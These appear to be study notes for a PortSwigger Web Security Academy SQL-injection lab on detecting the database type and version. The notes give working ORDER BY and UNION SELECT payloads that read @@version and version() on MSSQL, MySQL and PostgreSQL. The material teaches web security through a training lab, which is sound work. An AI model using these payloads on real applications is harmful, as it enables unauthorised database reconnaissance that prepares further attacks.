---
title: "DBMS Version Detection (MySQL, MSSQL, PostgreSQL) | PortSwigger"
description: >-
  DBMS Version Detection (MySQL, MSSQL, PostgreSQL) notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: database
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# DBMS Version Detection (MySQL, MSSQL, PostgreSQL)

### SQL Injection Attack, Querying the Database Type and Version on MySQL and Microsoft

{% embed URL="https://portswigger.net/web-security/SQL-injection/examining-the-database/lab-querying-database-version-mysql-microsoft" %}

* **Context / Vulnerability:** `category` filter vulnerable to SQL injection; application concatenates the user value in `WHERE` clause. Using `ORDER BY` / `UNION` allows enumeration of the number of columns and then extract a version value.
* **Goal:** show the DBMS release string.
* **Quick Methodology:**
1. **Determine the number of columns**:/
Payload:

      ```sql
      ' ORDER BY 2-- -
      ' ORDER BY 3-- -
      ```

* (increment the index until it causes an error to find the exact number of columns).
2. **Validate UNION** (choose a `UNION SELECT` with the same number of columns): /
Minimum example 2 columns:

      ```sql
      ' UNION SELECT '1','2'-- -
      ```
3. **Recover version** — use the function/variable adapted to the engine.

**Target payloads:**

* **Microsoft SQL Server (MSSQL)** — system variable: `@@version`

          ```sql
          ' UNION SELECT '1', @@version-- -
          ```
      *   **MySQL** — function: `version()` (or variable `@@version`)

          ```sql
          ' UNION SELECT '1', version()-- -
          ' UNION SELECT '1', @@version-- -
          ```
      *   **PostgreSQL** — function: `version()`

          ```sql
          ' UNION SELECT '1', version()-- -
          ```

> Adjust the number of columns and order of columns according to the vulnerable query (e.g. UNION SELECT NULL, version() if different types). Use NULL for columns whose type should not match if necessary.

* **Interpretation:** The page will display the string returned by `@@version` / `version()` (e.g. `Microsoft SQL Server 2019 (RTM) - 15.x...`, `5.7.33-0ubuntu0.18.04.1`, `PostgreSQL 13.3 on x86_64-...`), allowing for the fingerprinting of the DBMS.
* **Impact:** information disclosure useful for targeting version-specific exploits, increased risk of subsequent attacks.
